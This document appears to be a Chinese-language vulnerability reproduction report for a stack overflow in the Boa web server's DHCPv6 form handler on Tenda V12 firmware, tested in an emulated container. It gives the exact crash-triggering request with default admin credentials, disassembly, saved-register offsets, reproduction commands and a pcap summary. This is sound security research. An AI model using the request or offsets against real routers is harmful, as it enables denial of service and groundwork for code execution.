# VULN-v12-cmdi1-formdhcpv6 —— Tenda V12 V56.1.1.11 `/boaform/formDhcpv6Server` `nameServerIP` 参数栈缓冲区溢出（Boa 崩溃）（复现报告）

## 1. 结论

**复现结果：PASS**

- 目标：Tenda V12，固件 V56.1.1.11（MIPS32 大端 / uClibc 0.9.33；镜像 digest
  `sha256:e94c36333951ff50402b88c27fe8deda274cdeaee51fc5e939e09fb493cc4b86`）
- 发现来源：本轮用户要求深挖超危/高危漏洞（命令注入线 1，boa handler 切片 1 的 handler 逐个审）；
  本轮不是单 CVE 种子流程，未做 NVD 扩展。
- 漏洞组件：厂商 `boa`（Boa/0.93.15，`/bin/boa`，**未改动**）的 handler `formDhcpv6`
  （`0x466960`，由 `boaFormDefine` 以 `formDhcpv6Server` 注册，注册调用点 `0x425274`，
  URL `/boaform/formDhcpv6Server`）
- 触发：管理员登录（默认 `admin`/`admin`）后，向 `/boaform/formDhcpv6Server` 发
  `application/x-www-form-urlencoded` POST，字段 `dhcpdenable=2`、`addNameServer=1`、
  `nameServerIP=<≥120 字节的串>`
- 可观察现象（对照 → 触发）：
  - 对照 1：`nameServerIP=2001:db8::1`（11 字节）→ `HTTP 301 → /dhcpv6.asp`，随后
    `GET /admin/login.asp` → 200，Boa 存活
  - 对照 2：`nameServerIP` 119 字节（比 saved `$fp` 差 1 字节）→ `HTTP 301`，Boa 存活
  - 触发：`nameServerIP` 120 字节 → handler 回 `HTTP 301` 后 **Boa 进程死亡**；随后的
    `GET /admin/login.asp` 收到 `RST, ACK`（pcap 帧 89/91），3 次存活探测全部连接失败
- 证据（本目录）：
  - `evidence/VULN-v12-cmdi1-formdhcpv6.pcap` —— 91 帧真实抓包（30,860 字节，sha256 见
    `evidence/SHA256SUMS`）
  - `poc/vuln-v12-cmdi1-formdhcpv6.py` —— 可独立运行的 PoC，末行 `REPRO_VERDICT: PASS ...`
  - 本报告 —— 含静态反汇编、pcap 逐帧摘要、实测阈值与边界

## 2. 前置条件与边界

- 需要：能访问设备管理口 TCP 80（Boa 的 `/boaform/` 接口）。
- 需要管理员会话：`boa.conf` 配了 `Auth /boaform/admin /var/boaUser.passwd`，未登录的
  `POST /boaform/formDhcpv6Server` 被 Boa 网关 302 到 `/admin/login.asp`，handler 不执行。
  登录 `POST /boaform/admin/formLogin`（`save=Login&username=admin&password=admin`）→
  `301 /easySet.html`；Boa 按**源 IP** 记住授权，不设 cookie。默认凭据来自
  `/etc/config_default.xml` 的 `SUSER_NAME=admin`、`SUSER_PASSWORD=admin`（本镜像 entry 把它们
  写进 MIB）。
  - 另有一条独立的既有复现可绕开登录（`VULN-v12-misc-authbypass`：`auth_authorize` 前缀边界
    缺陷，未授权可达任意 handler）。本报告只按「管理员会话」路径复现，不依赖那条缺陷。
- 需要 `dhcpdenable=2`：`formDhcpv6` 开头读 `dhcpdenable`，`sscanf("%u")` 后 `mib_set(0xc6)`
  （`0x466a64`），随后 `mib_get(0xc6)` 必须等于 2 才能继续（`0x466b40 bne $v0,2 -> 0x467934`）。
- 需要 `addNameServer` 非空（`0x4671ec` → `0x467218 beqz`）；同时 `save`、`delAllNameServer`、
  `delNameServer` 均须为空（否则走别的分支）。不需要其它字段。
- 未覆盖 / 未验证（如实边界）：
  - 只证明到「栈溢出 → Boa 崩溃（DoS）」，**未**做 ROP / 可控 `$ra` 验证，不声称 RCE
    （saved `$ra` 距目的缓冲区 124 字节；写满 124 字节即可覆盖 `$ra`，本轮未做）；
  - 同函数另一个同根因字段 `domainStr`（`strcpy` 于 `0x46784c`，目的同样是 `fp+0xa8`）只做了
    静态定位，未单独做 PoC；
  - 未在物理设备上验证；未验证 WAN 侧可达性。

## 3. 复现环境

- 镜像：`docker image inspect --format '{{.Id}}'` →
  `sha256:e94c36333951ff50402b88c27fe8deda274cdeaee51fc5e939e09fb493cc4b86`
  （镜像名按脱敏约定不写前缀，用 `docker images --format '{{.Repository}}:{{.Tag}}' |
  grep ':56.1.1.11$'` 自发现）。
- 启动：`docker run -itdP --name <name> <image>`（`-P` 每次分配不同宿主端口，
  `docker port <name> 80/tcp` 现查；容器无提权参数）。就绪约 1–2 秒。
- 与真实设备的差异（仿真垫片，厂商 `boa` 原样未改，详见仓库 README）：
  1. 厂商 MIPS32 二进制经 `qemu-mips-static` + `chroot /v12root` 运行。
  2. `/bin/configd` 打了 `mib_init()` 强制成功的补丁，MIB 只有 entry 播种的
     `SUSER_NAME`/`SUSER_PASSWORD` 等少数项。
  3. **崩溃后 Boa 不会被 entry.sh 的 supervisor 拉起**：判活是
     `/busybox ps | /busybox grep -q 'qemu-mips-static /bin/boa'`，`ps` 输出包含 `grep`
     自身命令行（含该串），恒为真。触发崩溃后容器里 Boa 一直死着，**复跑（包括
     `repro-verify.sh` 再跑一遍 PoC）前必须 `docker restart`**。
  4. `docker restart` 之后 `-P` 的宿主端口**可能变化**，重启后重新 `docker port` 取端口。

## 4. 复现步骤（可重跑）

```bash
# 0) 镜像自发现 + 起新容器（每次触发崩溃后重来都从这步起）
IMG=$(docker images --format '{{.Repository}}:{{.Tag}}' | grep ':56\.1\.1\.11$' | head -1)
docker run -itdP --name v12lab "$IMG"
PORT=$(docker port v12lab 80/tcp | sed 's/.*://')
#   等 /admin/login.asp 返回 200（约 1–2 秒）

# 1) 单独跑 PoC（自带对照 + 触发）
REPRO_NONCE=RV-local-0000000000000001 \
  python3 poc/vuln-v12-cmdi1-formdhcpv6.py --target "http://127.0.0.1:$PORT"

# 2) 抓包 + 跑 PoC + 归档 + 回写 MANIFEST（macOS 无 /proc，用手工抓包路径）
KIT=/path/to/vul/kit
export PATH=/path/to/build/work/bin:$PATH     # Darwin 没有 timeout(1)，需要 GNOME timeout 垫片
bash "$KIT/scripts/capture-pcap.sh" start VULN-v12-cmdi1-formdhcpv6 \
     --port "$PORT" --iface lo0 --max-secs 20
#   记下 STARTED 行的 nonce
NONCE=RV-xxxxxxxxxxxxxxxxxxxxxxxx
REPRO_NONCE=$NONCE python3 poc/vuln-v12-cmdi1-formdhcpv6.py --target "http://127.0.0.1:$PORT"
#   等 dumpcap 按 --max-secs 自己退出（pid 在 ~/.cache/vuln-repro-capture/<tag>/dumpcap.pid）
bash "$KIT/scripts/capture-pcap.sh" stop VULN-v12-cmdi1-formdhcpv6 --summary
python3 <coord>/withlock.py bash "$KIT/scripts/capture-pcap.sh" archive \
     VULN-v12-cmdi1-formdhcpv6 evidence/VULN-v12-cmdi1-formdhcpv6.pcap
bash "$KIT/scripts/capture-pcap.sh" discard VULN-v12-cmdi1-formdhcpv6

# 3) 重启容器（上一轮 PoC 已把 Boa 打崩）、取新端口，用同一 nonce 复核并回写 MANIFEST
docker restart v12lab ; PORT=$(docker port v12lab 80/tcp | sed 's/.*://')
#   等 /admin/login.asp 200
python3 <coord>/withlock.py bash "$KIT/scripts/repro-verify.sh" \
     poc/vuln-v12-cmdi1-formdhcpv6.py --target "http://127.0.0.1:$PORT" \
     --cve VULN-v12-cmdi1-formdhcpv6 --nonce "$NONCE" --update-manifest
```

## 5. 判定依据（证据）

### 5.1 PCAP

- 文件：`evidence/VULN-v12-cmdi1-formdhcpv6.pcap`，91 帧，30,860 字节，sha256
  `d13775fa057e759a2f913b7e5d97ac46bd8f8d93e6f5d56ed85ff97dd7cc2b1a`
- 抓包参数（`evidence/MAP.tsv`）：iface `lo0`，filter `tcp port 56869`，
  2026-12-19T04:57:36Z → 2026-12-19T04:57:57Z，tag `VULN-v12-cmdi1-formdhcpv6`
- 本次运行 nonce：`RV-57817d230733ac2e05297a51`（`MANIFEST.json` 的 `nonce` 字段）。每个
  HTTP 请求都带 `X-Repro-Nonce` 头；PCAP 原始字节里在 8 帧出现（帧 5,17,29,41,53,65,77,89）：
  `tshark -r evidence/VULN-v12-cmdi1-formdhcpv6.pcap -Y 'tcp contains "RV-57817d230733ac2e05297a51"' -T fields -e frame.number`

逐帧摘要（`tshark -r ... -Y http -T fields -e frame.number -e http.request.method -e http.request.uri -e http.response.code`）：

| 帧 | 请求 | 响应帧 | 响应 | 说明 |
|---|---|---|---|---|
| 5 | `GET /admin/login.asp` | 9 | `200` | 基线：Boa 在线 |
| 17 | `POST /boaform/admin/formLogin` | 21 | `301 → /easySet.html` | 登录 admin/admin |
| 29 | `POST /boaform/formDhcpv6Server`（CL 85，`dhcpdenable=2&addNameServer=1&nameServerIP=2001%3Adb8%3A%3A1&submit-url=%2Fdhcpv6.asp`） | 33 | `301 → /dhcpv6.asp` | 对照 1：11 字节，正常返回 |
| 41 | `GET /admin/login.asp` | 45 | `200` | 对照 1：Boa 存活 |
| 53 | `POST /boaform/formDhcpv6Server`（CL 187，`nameServerIP` 119 字节） | 57 | `301 → /dhcpv6.asp` | 对照 2：差 1 字节到 saved `$fp` |
| 65 | `GET /admin/login.asp` | 69 | `200` | 对照 2：Boa 存活 |
| 77 | `POST /boaform/formDhcpv6Server`（CL 188，`nameServerIP` 120 字节） | 81 | `301 → /dhcpv6.asp` | 触发：NUL 落在 saved `$fp`@`fp+0x120`；响应发出后进程崩溃 |
| 89 | `GET /admin/login.asp` | — | **`RST, ACK`（帧 91）** | 触发后 Boa 已死，存活探测被重置（无 HTTP 响应） |

### 5.2 静态（厂商 `boa` 未改，反汇编）

`formDhcpv6` @ `0x466960`（`work/rootfs/bin/boa`，MIPS32 大端）：

```
0x46696c  addiu $sp, $sp, -0x128        ; frame = 0x128
0x466970  sw    $ra, 0x124($sp)         ; saved $ra
0x466974  sw    $fp, 0x120($sp)         ; saved $fp
...
0x4669b0  boaGetVar(req, "dhcpdenable", "")  ; sscanf "%u" -> mib_set(0xc6) @0x466a64
0x466b38  lw    $v0, 0x38($fp)          ; = mib_get(0xc6)
0x466b3c  addiu $t8, $zero, 2
0x466b40  bne   $v0, $t8, 0x467934      ; 只有 dhcpdenable=2 才继续
...
0x466f94  boaGetVar(req, "delAllNameServer", "")   ; 非空 -> mib_chain_clear(0x193) 结束
0x466ff0  boaGetVar(req, "delNameServer", "")
0x46701c  beqz  $t8, 0x4671e4           ; 两者为空 -> 进入 add 分支
0x4671ec  boaGetVar(req, "addNameServer", "")      ; 非空才进 (0x467218 beqz -> 0x467458)
...
0x467244  boaGetVar(req, "nameServerIP", "")       ; -> sw $v0, 0x3c($fp)
...
0x467364  addiu $t8, $fp, 0xa8          ; dst = fp+0xa8
0x467368  move  $a0, $t8
0x46736c  lw    $a1, 0x3c($fp)          ; src = nameServerIP
0x467370  lw    $t8, -0x6efc($gp)       ; GOT[strcpy] = 0x4cf420
0x467374  move  $t9, $t8
0x467378  jalr  $t9                     ; strcpy(fp+0xa8, nameServerIP)  ← 无长度检查
...
0x467398  jalr  mib_chain_add(0x193, fp+0xa8)
```

- 目的缓冲区：`$fp+0xa8`；帧 `0x128`，saved `$fp` 在 `$fp+0x120`（距目的 0x78 = 120 字节），
  saved `$ra` 在 `$fp+0x124`（距目的 0x7c = 124 字节）。
- 阈值实测与偏移吻合：`nameServerIP` 长度 L 写入 `0xa8..0xa8+L`（末尾 NUL 在 `0xa8+L`）。
  L=119 → NUL 在 `0x11f`，不碰 saved `$fp` → 存活；
  L=120 → NUL 在 `0x120`（saved `$fp` 的最高字节）→ 函数返回时 `lw $fp, 0x120($sp)` 得到被破坏的
  帧指针 → 崩溃。
- 同函数另一个同根因字段：`domainStr` → `strcpy(fp+0xa8, domainStr)`（`0x46784c`，`0x467838`
  起），偏移同样 120/124。

### 5.3 关键响应 / 观测

- 触发帧 77 的请求体：`dhcpdenable=2&addNameServer=1&nameServerIP=AAA…(120 个 A)…&submit-url=%2Fdhcpv6.asp`，
  请求头含 `X-Repro-Nonce: RV-57817d230733ac2e05297a51`。
- 触发帧 77 的响应是 `HTTP/1.0 301 Moved Permanently`（帧 79/81，`Location: /dhcpv6.asp`）——
  handler 先把重定向发出去，随后在函数返回路径上崩溃。
- 触发后 PoC 的存活探测 `GET /admin/login.asp`（帧 89）收到 `RST, ACK`（帧 91），没有 HTTP 响应。

## 6. 对照与判定标准

| 步骤 | 输入 | 预期 | 实测 |
|---|---|---|---|
| 基线 | `GET /admin/login.asp` | 200 | 200（帧 5/9） |
| 登录 | `POST /boaform/admin/formLogin`（admin/admin） | 301 | 301 → `/easySet.html`（帧 17/21） |
| 对照 1 | `dhcpdenable=2&addNameServer=1&nameServerIP=2001:db8::1` | 301，存活 | 301 → `/dhcpv6.asp`；`GET /admin/login.asp` 200（帧 29-45） |
| 对照 2 | 同前，`nameServerIP` 119 字节 | 301，存活 | 301；200（帧 53-69） |
| 触发 | 同前，`nameServerIP` 120 字节 | 崩溃 | 301 后 Boa 死亡；探测被 RST（帧 77-91） |

判定：`poc/vuln-v12-cmdi1-formdhcpv6.py` 的 5 条 `[PASS]` 全部成立，退出码 0；
`repro-verify.sh` 复核 PCAP 含本次 nonce、sha/帧数与 `SHA256SUMS` 一致 → `REPRO_VERIFY: PASS`。

## 7. 没测 / 未成功的部分（如实边界）

- **只证明到「栈溢出 → Boa 崩溃（DoS）」**；没有构造可控 `$ra` / ROP / 可控跳转，因此
  **不声称 RCE**。saved `$ra` 距缓冲区 124 字节，长度 ≥124 时会把 `$ra` 写成攻击者字节
  （`0x41414141` 之类），但那只是崩溃地址可控，能否变成代码执行未验证。
- 未在物理设备上验证；未验证 WAN 侧可达性；未验证其它固件版本/型号。
- `domainStr` 分支（`0x46784c`）只做了静态定位，未单独做 PoC。
- 本轮在切片 1 还静态确认了若干无界 `strcpy`/`snprintf` 的候选（如 `formIPsec`、
  `form3GConf` 的 strncpy 等），其中 `formIPsec` 另有同行在跟；本报告只交付已完整验证
  的三个（`formDhcpv6`/`formDOMAINBLK`/`formIPv6Route`）。

## 8. 参考

- 无公开公告（本轮为自研挖掘，非种子 CVE 流程）；厂商 `boa`（Boa/0.93.15）未改动，
  上述地址与指令均来自 `work/rootfs/bin/boa` 的静态反汇编（`work/boa_syms.txt` 符号表）。
- 相关交付件：`evidence/VULN-v12-cmdi1-formdomainblk.pcap`、
  `evidence/VULN-v12-cmdi1-formipv6route.pcap`（同类栈溢出，另两份报告）。
